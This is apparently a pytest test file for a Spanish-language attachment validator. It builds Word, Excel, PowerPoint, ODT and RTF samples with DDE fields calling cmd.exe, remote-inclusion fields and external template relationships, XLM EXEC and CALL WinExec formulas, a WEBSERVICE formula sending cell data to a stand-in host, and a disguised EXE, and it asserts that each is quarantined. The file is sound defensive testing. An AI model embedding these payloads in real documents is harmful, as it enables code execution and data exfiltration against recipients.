"""Contenido activo en ofimática: campos, relaciones externas, partes internas, hojas de cálculo, acciones y RTF."""
from __future__ import annotations

import io
import struct
import zipfile
from collections.abc import Callable

import pytest

from muestras import generar_muestras as gm
from radicacion.config import Config
from radicacion.seguridad import detectar_mime, nombre_con_extension_real, validar_anexo

pytestmark = pytest.mark.seguridad

NS_W = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
NS_R = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
NS_PKG = "http://schemas.openxmlformats.org/package/2006/relationships"
DESTINO = "servidor-ejemplo.invalid"
EXE = b"MZ\x90\x00" + b"\x00" * 0x3A + (0x80).to_bytes(4, "little") + b"\x00" * 0x40 + b"PE\x00\x00" + bytes(64)


@pytest.fixture
def cfg() -> Config:
    return Config()


def _codigos(hallazgos, severidad: str | None = None) -> set[str]:
    return {h.codigo for h in hallazgos if severidad is None or h.severidad == severidad}


def _bloqueantes(nombre: str, contenido: bytes, cfg: Config) -> set[str]:
    return _codigos(validar_anexo(nombre, contenido, cfg, renombrable=True), "bloqueante")


def _cuarentena(nombre: str, contenido: bytes, cfg: Config) -> set[str]:
    """Contenido activo neutralizado: el documento se lee sin él y el original queda en cuarentena."""
    return _codigos(validar_anexo(nombre, contenido, cfg, renombrable=True), "cuarentena")


def parchear(base: bytes, cambios: dict[str, bytes | Callable[[bytes], bytes]]) -> bytes:
    origen = zipfile.ZipFile(io.BytesIO(base))
    salida = io.BytesIO()
    with zipfile.ZipFile(salida, "w", zipfile.ZIP_DEFLATED) as z:
        for info in origen.infolist():
            datos = origen.read(info)
            cambio = cambios.get(info.filename)
            z.writestr(info.filename, cambio(datos) if callable(cambio) else cambio if cambio is not None else datos)
        for nombre, cambio in cambios.items():
            if nombre not in origen.namelist():
                z.writestr(nombre, cambio(b"") if callable(cambio) else cambio)
    return salida.getvalue()


def docx() -> bytes:
    return gm.docx("Carta", ["Solicito copia del dictamen."], [["Campo", "Valor"]])


def en_cuerpo(xml: str) -> Callable[[bytes], bytes]:
    return lambda d: d.replace(b"<w:body>", b"<w:body>" + xml.encode("utf-8"), 1)


def con_relacion(relacion: str) -> Callable[[bytes], bytes]:
    def cambio(datos: bytes) -> bytes:
        base = datos or f'<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="{NS_PKG}"></Relationships>'.encode()
        return base.replace(b"</Relationships>", relacion.encode() + b"</Relationships>")
    return cambio


def con_tipo(xml: str) -> Callable[[bytes], bytes]:
    return lambda d: d.replace(b"</Types>", xml.encode() + b"</Types>")


def campo(instruccion: str, partes: int = 1) -> str:
    tramo = max(1, len(instruccion) // partes)
    trozos = [instruccion[i:i + tramo] for i in range(0, len(instruccion), tramo)]
    instr = "".join(f'<w:r><w:instrText xml:space="preserve">{t}</w:instrText></w:r>' for t in trozos)
    return (f'<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r>{instr}'
            f'<w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>resultado</w:t></w:r>'
            f'<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>')


def docx_con_campo(instruccion: str, partes: int = 1) -> bytes:
    return parchear(docx(), {"word/document.xml": en_cuerpo(campo(instruccion, partes))})


def docx_con_parte(parte: str, raiz: str, tipo_rel: str, tipo_contenido: str, interior: str) -> bytes:
    xml = f'<?xml version="1.0" encoding="UTF-8"?><w:{raiz} xmlns:w="{NS_W}" xmlns:r="{NS_R}">{interior}</w:{raiz}>'
    return parchear(docx(), {
        parte: xml.encode(),
        "word/_rels/document.xml.rels": con_relacion(
            f'<Relationship Id="rIdX" Type="{NS_R}/{tipo_rel}" Target="{parte.split("/", 1)[1]}"/>'),
        "[Content_Types].xml": con_tipo(f'<Override PartName="/{parte}" ContentType="{tipo_contenido}"/>'),
    })


DDE = 'DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k echo prueba"'
TIPO_WORD = "application/vnd.openxmlformats-officedocument.wordprocessingml"


CAMPOS_ACTIVOS = {
    "dde_partido_en_tres": docx_con_campo(f" {DDE} ", partes=3),
    "dde_letra_por_letra": docx_con_campo(f" {DDE} ", partes=len(DDE) + 2),
    "fldsimple_comillas_simples": parchear(docx(), {"word/document.xml": en_cuerpo(
        f"<w:p><w:fldSimple w:instr='{DDE}'><w:r><w:t>x</w:t></w:r></w:fldSimple></w:p>")}),
    "fldsimple_con_entidad": parchear(docx(), {"word/document.xml": en_cuerpo(
        '<w:p><w:fldSimple w:instr="&#68;DE cmd &quot;/c echo prueba&quot;"><w:r><w:t>x</w:t></w:r>'
        "</w:fldSimple></w:p>")}),
    "pie_2": docx_con_parte("word/footer2.xml", "ftr", "footer", f"{TIPO_WORD}.footer+xml", campo(f" {DDE} ")),
    "notas_al_pie": docx_con_parte("word/footnotes.xml", "footnotes", "footnotes", f"{TIPO_WORD}.footnotes+xml",
                                   f'<w:footnote w:id="1">{campo(f" {DDE} ")}</w:footnote>'),
    "comentarios": docx_con_parte("word/comments.xml", "comments", "comments", f"{TIPO_WORD}.comments+xml",
                                  f'<w:comment w:id="0" w:author="R">{campo(f" {DDE} ")}</w:comment>'),
    "includetext_unc": docx_con_campo(f' INCLUDETEXT "\\\\\\\\{DESTINO}\\\\compartido\\\\x.docx" '),
    "includetext_unc_sin_escapar": docx_con_campo(f' INCLUDETEXT "\\\\{DESTINO}\\compartido\\x.docx" '),
    "includepicture_http": docx_con_campo(f' INCLUDEPICTURE "http://{DESTINO}/p.png" \\d '),
    "link_unc": docx_con_campo(f' LINK Excel.Sheet.12 "\\\\\\\\{DESTINO}\\\\c\\\\libro.xlsx" "Hoja1!F1C1" \\a '),
}
CAMPOS_ACTIVOS["anidado"] = parchear(docx(), {"word/document.xml": en_cuerpo(
    '<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText> IF 1 = 1 "</w:instrText></w:r>'
    '<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText> DDE</w:instrText></w:r>'
    '<w:r><w:instrText>AUTO cmd "/c echo prueba" </w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r>'
    '<w:r><w:instrText>" </w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>')})

CAMPOS_LEGITIMOS = {
    "pagina": docx_con_campo(" PAGE \\* MERGEFORMAT ", partes=2),
    "hipervinculo": docx_con_campo(' HYPERLINK "https://positiva.gov.co/tramites" '),
    "tabla_de_contenido": docx_con_campo(' TOC \\o "1-3" \\h \\z \\u '),
    "fecha": parchear(docx(), {"word/document.xml": en_cuerpo(
        "<w:p><w:fldSimple w:instr=' DATE \\@ \"d/MM/yyyy\" '><w:r><w:t>1/01/2026</w:t></w:r></w:fldSimple></w:p>")}),
    "imagen_local": docx_con_campo(' INCLUDEPICTURE "C:\\\\Imagenes\\\\firma.png" \\* MERGEFORMAT '),
    "vinculo_local": docx_con_campo(' LINK Excel.Sheet.12 "C:\\\\Informes\\\\libro.xlsx" "Hoja1!F1C1" \\a '),
    "texto_que_menciona_dde": parchear(docx(), {"word/document.xml": en_cuerpo(
        "<w:p><w:r><w:t>Informe DDE y DDEAUTO del área; INCLUDETEXT es un campo de Word.</w:t></w:r></w:p>")}),
}


@pytest.mark.parametrize("nombre", sorted(CAMPOS_ACTIVOS))
def test_campo_dde_o_inclusion_remota_se_bloquea_en_cualquier_parte(cfg, nombre):
    assert _cuarentena("carta.docx", CAMPOS_ACTIVOS[nombre], cfg) & {"ooxml_dde", "ooxml_campo_remoto"}


@pytest.mark.parametrize("nombre", sorted(CAMPOS_LEGITIMOS))
def test_campo_legitimo_no_se_bloquea(cfg, nombre):
    assert not _bloqueantes("carta.docx", CAMPOS_LEGITIMOS[nombre], cfg)


def docx_con_plantilla(atributo_modo: str, destino: str = f"https://{DESTINO}/plantilla.dotm") -> bytes:
    relacion = f'<Relationship Id="rIdP" Type="{NS_R}/attachedTemplate" Target="{destino}" {atributo_modo}/>'
    return parchear(docx(), {"word/_rels/settings.xml.rels": con_relacion(relacion)})


def docx_con_relacion(tipo: str, destino: str) -> bytes:
    relacion = f'<Relationship Id="rIdE" Type="{NS_R}/{tipo}" Target="{destino}" TargetMode="External"/>'
    return parchear(docx(), {"word/_rels/document.xml.rels": con_relacion(relacion)})


@pytest.mark.parametrize("contenido", [
    docx_con_plantilla("TargetMode='External'"),
    docx_con_plantilla('TargetMode = "External"'),
    docx_con_plantilla('TargetMode="&#69;xternal"'),
    docx_con_plantilla('TargetMode=" External "'),
    docx_con_relacion("oleObject", f"https://{DESTINO}/objeto.bin"),
    docx_con_relacion("frame", f"https://{DESTINO}/marco.html"),
    docx_con_relacion("subDocument", f"https://{DESTINO}/sub.docx"),
    docx_con_relacion("image", f"file://{DESTINO}/compartido/logo.png"),
    docx_con_relacion("image", f"\\\\{DESTINO}\\compartido\\logo.png"),
], ids=["comillas_simples", "espacios", "entidad", "valor_con_espacios", "ole", "marco", "subdocumento",
        "imagen_file", "imagen_unc"])
def test_relacion_externa_activa_o_de_red_se_bloquea(cfg, contenido):
    assert "ooxml_referencia_externa" in _cuarentena("carta.docx", contenido, cfg)


@pytest.mark.parametrize("contenido", [
    docx_con_relacion("hyperlink", "https://positiva.gov.co/tramites"),
    docx_con_relacion("hyperlink", f"https://{DESTINO}/pagina"),
    docx_con_relacion("hyperlink", f"file://{DESTINO}/compartido/acta.pdf"),
    docx_con_relacion("image", "file:///C:/Imagenes/firma.png"),
    docx_con_plantilla("", "plantilla.dotx"),
], ids=["hipervinculo_permitido", "hipervinculo_otro_dominio", "hipervinculo_a_carpeta_compartida",
        "imagen_local", "plantilla_interna"])
def test_relacion_externa_normal_no_se_bloquea(cfg, contenido):
    assert not _bloqueantes("carta.docx", contenido, cfg)


def emf() -> bytes:
    """Metarchivo EMF mínimo (cabecera EMR_HEADER y registro EOF)."""
    cabecera = struct.pack("<II", 1, 88) + bytes(32) + b" EMF" + struct.pack("<IIIHHIII", 0x10000, 108, 2, 1, 0, 0, 0,
                                                                              0) + bytes(16)
    return cabecera + struct.pack("<IIIII", 14, 20, 0, 16, 20)


def docx_con_parte_binaria(ruta: str, datos: bytes, tipo_rel: str, extension: str, tipo_contenido: str) -> bytes:
    return parchear(docx(), {
        ruta: datos,
        "word/_rels/document.xml.rels": con_relacion(
            f'<Relationship Id="rIdB" Type="{NS_R}/{tipo_rel}" Target="{ruta.split("/", 1)[1]}"/>'),
        "[Content_Types].xml": con_tipo(f'<Default Extension="{extension}" ContentType="{tipo_contenido}"/>'),
    })


RTF_OBJETO = (rb"{\rtf1\ansi Documento {\object\objemb{\*\objclass Equation.3}{\*\objdata 0105000002000000}}}")
SVG = b'<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><rect width="10" height="10"/></svg>'


@pytest.mark.parametrize("contenido", [
    docx_con_parte_binaria("word/media/image1.png", EXE, "image", "png", "image/png"),
    docx_con_parte_binaria("word/embeddings/objeto.bin", gm.cfb({"\x01Ole10Native": b"echo prueba"}), "oleObject",
                           "bin", "application/vnd.openxmlformats-officedocument.oleObject"),
    docx_con_parte_binaria("word/afchunk.rtf", RTF_OBJETO, "aFChunk", "rtf", "application/rtf"),
    docx_con_parte_binaria("word/media/image2.svg", SVG.replace(b"<rect", b"<script>/**/</script><rect"), "image",
                           "svg", "image/svg+xml"),
    docx_con_parte_binaria("word/media/image3.xml", EXE, "image", "xml", "image/png"),
], ids=["exe_en_media", "ole_con_otro_nombre", "altchunk_rtf_con_objeto", "svg_con_script", "exe_con_nombre_xml"])
def test_parte_interna_peligrosa_se_bloquea_por_su_tipo_real(cfg, contenido, request):
    """."""
    activo = request.node.callspec.id in ("altchunk_rtf_con_objeto", "svg_con_script", "ole_con_otro_nombre")
    assert (_cuarentena if activo else _bloqueantes)("carta.docx", contenido, cfg)


@pytest.mark.parametrize("contenido", [
    docx_con_parte_binaria("word/media/image1.emf", emf(), "image", "emf", "image/x-emf"),
    docx_con_parte_binaria("word/media/image2.svg", SVG, "image", "svg", "image/svg+xml"),
    docx_con_parte_binaria("word/media/image3.png", gm.png_con_texto(["Firma"]), "image", "png", "image/png"),
    docx_con_parte_binaria("word/afchunk.rtf", rb"{\rtf1\ansi Texto importado\par}", "aFChunk", "rtf",
                           "application/rtf"),
    docx_con_parte_binaria("word/afchunk.htm", b"<html><body><p>Texto importado</p></body></html>", "aFChunk",
                           "htm", "text/html"),
    docx_con_parte_binaria("word/embeddings/Hoja.xlsx", gm.xlsx({"Hoja": [["a", 1]]}), "package", "xlsx",
                           "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"),
], ids=["emf", "svg_sin_script", "png", "altchunk_rtf_simple", "altchunk_html_simple", "hoja_incrustada"])
def test_parte_interna_legitima_no_se_bloquea(cfg, contenido):
    assert not _bloqueantes("carta.docx", contenido, cfg)


def xlsx_con_configuracion_de_impresora() -> bytes:
    base = gm.xlsx({"Hoja": [["Radicado", "Valor"], ["2026-0001", 1500]]})
    return parchear(base, {
        "xl/printerSettings/printerSettings1.bin": "Microsoft Print to PDF".encode("utf-16-le") + bytes(200),
        "xl/worksheets/_rels/sheet1.xml.rels": con_relacion(
            f'<Relationship Id="rIdI" Type="{NS_R}/printerSettings" Target="../printerSettings/printerSettings1.bin"/>'),
        "[Content_Types].xml": con_tipo('<Default Extension="bin" ContentType="application/vnd.openxmlformats-'
                                        'officedocument.spreadsheetml.printerSettings"/>'),
    })


@pytest.mark.parametrize("nombre,contenido,real", [
    ("carta.doc", docx_con_parte_binaria("word/media/image1.emf", emf(), "image", "emf", "image/x-emf"), "carta.docx"),
    ("cuadro.xls", xlsx_con_configuracion_de_impresora(), "cuadro.xlsx"),
])
def test_ooxml_valido_renombrado_se_valida_como_su_formato(cfg, nombre, contenido, real):
    h = validar_anexo(nombre, contenido, cfg, renombrable=True)
    assert not _codigos(h, "bloqueante")
    assert "extension_corregida" in _codigos(h, "informativo")
    assert nombre_con_extension_real(nombre, detectar_mime(contenido, nombre)) == real


def test_ooxml_renombrado_con_exe_en_media_se_bloquea(cfg):
    contenido = docx_con_parte_binaria("word/media/image1.png", EXE, "image", "png", "image/png")
    assert _bloqueantes("carta.doc", contenido, cfg)


def xlsx_con_formula(formula: str) -> bytes:
    import re
    from xml.sax.saxutils import escape

    fila = f'<sheetData><row r="1"><c r="A1"><f>{escape(formula)}</f><v>0</v></c></row></sheetData>'.encode()
    base = gm.xlsx({"Hoja": [["Radicado", "Fecha"]]})
    return parchear(base, {"xl/worksheets/sheet1.xml": lambda d: re.sub(
        rb"<sheetData>.*</sheetData>|<sheetData/>", fila, d, count=1, flags=re.DOTALL)})


def xlsx_con_parte(ruta: str, xml: str, tipo_rel: str, tipo_contenido: str) -> bytes:
    return parchear(gm.xlsx({"Hoja": [["a"]]}), {
        ruta: xml.encode(),
        "xl/_rels/workbook.xml.rels": con_relacion(
            f'<Relationship Id="rIdZ" Type="{tipo_rel}" Target="{ruta.split("/", 1)[1]}"/>'),
        "[Content_Types].xml": con_tipo(f'<Override PartName="/{ruta}" ContentType="{tipo_contenido}"/>'),
    })


NS_SML = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
MACROHOJA = (f'<?xml version="1.0"?><xm:macrosheet xmlns="{NS_SML}" xmlns:xm="http://schemas.microsoft.com/office/'
             'excel/2006/main"><sheetData><row r="1"><c r="A1"><f>EXEC("cmd /c echo prueba")</f></c></row>'
             "</sheetData></xm:macrosheet>")
DDE_LINK = (f'<?xml version="1.0"?><externalLink xmlns="{NS_SML}"><ddeLink ddeService="cmd" ddeTopic="/c echo prueba">'
            '<ddeItems><ddeItem name="A0" advise="1"/></ddeItems></ddeLink></externalLink>')


@pytest.mark.parametrize("contenido", [
    xlsx_con_formula("cmd|' /C echo prueba'!A0"),
    xlsx_con_formula("SUM(1+1)*cmd|' /C echo prueba'!A0"),
    xlsx_con_formula(f'_xlfn.WEBSERVICE("http://{DESTINO}/?d="&B1)'),
    xlsx_con_formula('CALL("kernel32","WinExec","JCJ","cmd",0)'),
    xlsx_con_parte("xl/macrosheets/sheet1.xml", MACROHOJA, "http://schemas.microsoft.com/office/2006/relationships/"
                   "xlMacrosheet", "application/vnd.ms-excel.macrosheet+xml"),
    xlsx_con_parte("xl/hojas/sheet9.xml", MACROHOJA, "http://schemas.microsoft.com/office/2006/relationships/"
                   "xlMacrosheet", "application/vnd.ms-excel.macrosheet+xml"),
    xlsx_con_parte("xl/externalLinks/externalLink1.xml", DDE_LINK, f"{NS_R}/externalLink",
                   "application/vnd.openxmlformats-officedocument.spreadsheetml.externalLink+xml"),
], ids=["dde", "dde_en_expresion", "webservice", "call", "macrohoja", "macrohoja_con_otra_ruta", "ddelink"])
def test_hoja_con_dde_macros_xlm_o_funciones_de_red_se_bloquea(cfg, contenido):
    assert _cuarentena("datos.xlsx", contenido, cfg) & {"ooxml_dde", "macros", "ooxml_funcion_peligrosa"}


@pytest.mark.parametrize("formula", [
    "SUM(A1:A10)", 'IF(A1="a|b",1,0)', "'Hoja|1'!A1+1", 'HYPERLINK("https://positiva.gov.co","Portal")',
    'CONCATENATE("Calle ", B2, " | ", C2)', "VLOOKUP(A2,'[Libro de pagos.xlsx]Hoja1'!$A:$B,2,FALSE)",
])
def test_formula_legitima_no_se_bloquea(cfg, formula):
    assert not _bloqueantes("datos.xlsx", xlsx_con_formula(formula), cfg)


def pptx_con_accion(accion: str) -> bytes:
    from pptx import Presentation

    presentacion = Presentation()
    presentacion.slides.add_slide(presentacion.slide_layouts[5]).shapes.title.text = "Soporte"
    salida = io.BytesIO()
    presentacion.save(salida)
    return parchear(salida.getvalue(), {"ppt/slides/slide1.xml": lambda d: d.replace(
        b"</p:sld>", f'<a:hlinkClick r:id="" action="{accion}"/></p:sld>'.encode(), 1)})


@pytest.mark.parametrize("accion,bloquea", [
    ("ppaction&#58;//program", True), ("PPACTION://MACRO?name=x", True), ("ppaction://ole?verb=0", True),
    ("ppaction://hlinksldjump", False), ("ppaction://hlinkshowjump?jump=nextslide", False),
])
def test_accion_de_diapositiva(cfg, accion, bloquea):
    assert bool(_cuarentena("diapositivas.pptx", pptx_con_accion(accion), cfg)) is bloquea


def odt(contenido: str) -> bytes:
    salida = io.BytesIO()
    with zipfile.ZipFile(salida, "w") as z:
        z.writestr(zipfile.ZipInfo("mimetype"), "application/vnd.oasis.opendocument.text")
        z.writestr("content.xml", (
            '<?xml version="1.0" encoding="UTF-8"?><office:document-content '
            'xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
            'xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0" xmlns:xlink="http://www.w3.org/1999/xlink" '
            'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0">'
            f"<office:body><office:text>{contenido}</office:text></office:body></office:document-content>"))
        z.writestr("META-INF/manifest.xml", "<manifest:manifest/>")
    return salida.getvalue()


@pytest.mark.parametrize("contenido,bloquea", [
    ('<text:a xlink:href="vnd.sun.star.script&#58;Tools.Misc.Run?language=Basic">Ver</text:a>', True),
    ('<text:a xlink:href="macro&#58;//./Standard.Module1.Main">Ver</text:a>', True),
    ('<table:table-cell table:formula="of:=DDE(&quot;cmd&quot;;&quot;/c echo prueba&quot;;&quot;A0&quot;)"/>', True),
    ('<text:a xlink:href="https://positiva.gov.co/tramites">Portal</text:a>', False),
    ('<table:table-cell table:formula="of:=SUM([.A1:.A9])"/>', False),
    ("<text:p>El script de la macro se describe en el anexo técnico.</text:p>", False),
])
def test_odt_con_entidades_se_revisa_tras_resolverlas(cfg, contenido, bloquea):
    assert bool(_cuarentena("carta.odt", odt(contenido), cfg)) is bloquea


def rtf_con_campo(relleno: int, instruccion: bytes) -> bytes:
    return (rb"{\rtf1\ansi Hola {\field{\*\fldinst {\*\relleno " + b"x" * relleno + rb"} " + instruccion +
            rb"}{\fldrslt resultado}}}")


@pytest.mark.parametrize("contenido", [
    rtf_con_campo(700, rb'INCLUDETEXT "\\\\servidor-ejemplo.invalid\\c\\x.docx"'),
    rtf_con_campo(50_000, rb'DDEAUTO cmd "/c echo prueba"'),
    rb"{\rtf1{\field{\*\fldinst {IN}{CLUDE}{PICTURE} " + b"x" * 2000 + rb"}{\fldrslt r}}}",
    rb"{\rtf1{\field{\*\fldinst \'44\'44E cmd}{\fldrslt r}}}",
], ids=["include_lejano", "dde_muy_lejano", "partido_en_grupos", "hexadecimal"])
def test_rtf_campo_activo_se_bloquea_aunque_este_lejos_o_partido(cfg, contenido):
    assert "rtf_campo_activo" in _cuarentena("carta.rtf", contenido, cfg)


@pytest.mark.parametrize("contenido", [
    rtf_con_campo(5000, rb"PAGE \\* MERGEFORMAT"),
    rb"{\rtf1{\field{\*\fldinst HYPERLINK " + b'"https://positiva.gov.co"' + rb"}{\fldrslt Portal}}"
    rb" Texto sobre DDE en el cuerpo.}",
    rb"{\rtf1{\pict\pngblip " + b"89504e47" * 5000 + rb"}{\field{\*\fldinst DATE}{\fldrslt hoy}}}",
], ids=["pagina_con_relleno", "hipervinculo", "imagen_y_fecha"])
def test_rtf_con_campos_legitimos_no_se_bloquea(cfg, contenido):
    assert not _bloqueantes("carta.rtf", contenido, cfg)
